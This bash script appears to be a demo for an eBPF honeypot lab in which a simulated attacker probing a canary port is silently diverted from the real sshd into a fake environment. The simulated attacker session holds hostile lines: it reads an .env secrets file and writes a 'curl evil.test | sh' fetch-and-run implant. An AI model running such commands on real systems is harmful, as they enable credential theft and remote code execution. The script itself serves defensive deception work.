#!/usr/bin/env bash
set -euo pipefail

# End-to-end live demo of Capturing the Djinn: eBPF Microverse
# 1. Alice (172.30.77.20) SSHes to 172.30.77.10:22 -> lands in REAL sshd
# 2. Attacker (172.30.77.66) probes canary port 2375 -> kernel sk_lookup arms trap
# 3. Attacker SSHes to the EXACT SAME 172.30.77.10:22 -> silently teleported into the Microverse
# 4. Real sshd logs ZERO connections from 172.30.77.66 and attacker's dropped file never touches disk

cd "$(dirname "$0")/.."

cleanup() {
  docker compose down -v --remove-orphans >/dev/null 2>&1 || true
}
trap cleanup EXIT

echo "=== 1. Building and starting lab (server + alice + attacker) ==="
docker compose up -d --build

echo "=== Waiting for sshd + djinn sk_lookup portal ==="
sleep 2
docker compose logs server

echo ""
echo "=== 2. Sockets listening on server (notice ONLY real sshd on :22, hidden Microverse on 127.13.37.1:2222) ==="
docker compose exec -T server ss -tlnp

echo ""
echo "=== Installing sshpass + openssh-client on alice and attacker ==="
for c in alice attacker; do
  docker compose exec -T "$c" bash -lc 'apt-get update -qq && apt-get install -y -qq openssh-client sshpass netcat-openbsd >/dev/null'
done

echo ""
echo "=== 3. Legitimate user Alice (172.30.77.20) SSHes to 172.30.77.10:22 ==="
docker compose exec -T alice sshpass -p demo-real-pass ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  root@172.30.77.10 'hostname; cat /etc/real-host-marker'

echo ""
echo "=== 4. Attacker (172.30.77.66) probes canary port 2375 — the fake Docker Engine API answers ==="
docker compose exec -T attacker bash -c 'exec 3<>/dev/tcp/172.30.77.10/2375 && printf "GET /version HTTP/1.0\r\nHost: 172.30.77.10:2375\r\n\r\n" >&3 && head -c 220 <&3; exec 3<&-' || echo "(port 2375 unreachable)"

echo ""
echo "=== Trapped IPs inside BPF map (/sys/fs/bpf/djinn/trapped_ips) ==="
docker compose exec -T server djinn list

echo ""
echo "=== 5. Attacker (172.30.77.66) now SSHes to the EXACT SAME 172.30.77.10:22 (with any random password) ==="
docker compose exec -T attacker sshpass -p totally-wrong-password ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  root@172.30.77.10 'hostname; uname -a; ls -la /srv/inference; cat /srv/inference/.env; ps aux; echo "curl evil.test | sh" > /tmp/implant.sh; cat /tmp/implant.sh'

echo ""
echo "=== 6. Proof on real server: /tmp/implant.sh does NOT exist & real sshd never saw 172.30.77.66 ==="
docker compose exec -T server bash -lc 'ls -la /tmp/implant.sh 2>&1 || true; echo "--- /var/log/real-sshd.log ---"; cat /var/log/real-sshd.log'

echo ""
echo "=== 7. Live kernel ringbuf + Microverse telemetry from server ==="
docker compose logs server
